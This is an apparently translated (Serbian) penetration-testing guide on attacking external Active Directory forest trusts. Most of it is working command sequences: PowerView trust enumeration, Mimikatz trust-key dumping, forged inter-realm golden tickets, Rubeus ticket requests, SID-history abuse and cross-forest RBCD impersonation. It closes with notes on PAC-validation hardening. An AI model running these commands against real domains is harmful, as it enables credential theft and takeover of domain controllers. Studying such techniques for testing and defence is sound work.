# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Eksterni šumski domen – jednosmerni (ulazni) ili dvosmerni

{{#include ../../banners/hacktricks-training.md}}

U ovom scenariju eksterni domen veruje vašem domenu (ili oba domena veruju jedan drugom), tako da možete ostvariti određeni pristup njemu.

## <span class="translation-source-anchor" id="enumeration"></span>Enumeracija

Pre svega, potrebno je da **izvršite enumeraciju** **poverenja**:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` omogućavaju vam da brzo utvrdite da li će putevi zloupotrebe između šuma (RBCD, SIDHistory) verovatno funkcionisati bez dodatnih preduslova.<sup>[[2]](#references)</sup>

Prethodnom enumeracijom utvrđeno je da se korisnik **`crossuser`** nalazi u grupi **`External Admins`** , koja ima **administratorski pristup** **kontroleru domena eksternog domena**.

## <span class="translation-source-anchor" id="initial-access"></span>Početni pristup

Ako **niste mogli** da pronađete nikakav **poseban** pristup svog korisnika u drugom domenu, možete se vratiti na metodologiju za AD i pokušati da **povećate privilegije sa neprivilegovanog korisnika** (na primer, metodama kao što je kerberoasting):

Možete koristiti **Powerview funkcije** da biste **izvršili enumeraciju** **drugog domena** pomoću parametra `-Domain`, kao u primeru:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Impersonacija

### <span class="translation-source-anchor" id="logging-in"></span>Prijavljivanje

Korišćenjem uobičajenog načina prijavljivanja sa akreditivima korisnika koji ima pristup eksternom domenu trebalo bi da možete da pristupite:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Zloupotreba istorije SID-ova

Možete zloupotrebiti i [**istoriju SID-ova**](sid-history-injection.md) preko šumskog poverenja.

Ako se korisnik migrira **iz jednog šuma u drugi** , a **filtriranje SID-ova nije omogućeno**, moguće je **dodati SID iz drugog šuma**, i taj **SID** će biti **dodat** u **korisnikov token** prilikom autentifikacije **preko poverenja**.

> [!WARNING]
> Podsećanja radi, ključ za potpisivanje možete dobiti pomoću
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Možete **potpisati pomoću** **pouzdanog** ključa **TGT koji se predstavlja kao** korisnik aktuelnog domena.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Potpuna impersonacija korisnika

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>RBCD između šuma kada kontrolišete nalog računara u šumu koji ukazuje poverenje (bez SID filtriranja / selektivne autentifikacije)

Ako vas strani principal (FSP) stavlja u grupu koja može da upisuje objekte računara u šumu koji ukazuje poverenje (npr. `Account Operators`, prilagođena grupa za obezbeđivanje resursa), možete da konfigurišete **delegiranje ograničeno na osnovu resursa** na ciljnom računaru u tom šumu i da se predstavljate kao bilo koji korisnik u njemu:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Ovo funkcioniše samo kada je **SelectiveAuthentication onemogućen** i kada **filtriranje SID-ova** ne uklanja SID koji kontrolišete. Ovo je brz način za bočno kretanje koji ne zahteva falsifikovanje SIDHistory i često se previde tokom provere poverenja.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Pojačana validacija PAC-a

Ažuriranja validacije potpisa PAC-a za **CVE-2024-26248**/**CVE-2024-29056** uvode obavezno potpisivanje tiketa između šuma. U **režimu kompatibilnosti**, falsifikovani PAC/SIDHistory/S4U putevi između domena i dalje mogu da funkcionišu na nezakrpljenim DC-ovima. U **režimu sprovođenja**, nepotpisani ili izmenjeni PAC podaci koji prolaze kroz šumsku poverljivu vezu se odbacuju, osim ako nemate i ključ poverljive veze ciljne šume. Zamene u registru (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) mogu da oslabe ovu zaštitu dok su dostupne.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Microsoft KB5037754 – izmene PAC validacije za CVE-2024-26248 i CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [Specifikacija MS-PAC – detalji o filtriranju SID-ova i transformaciji zahteva](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
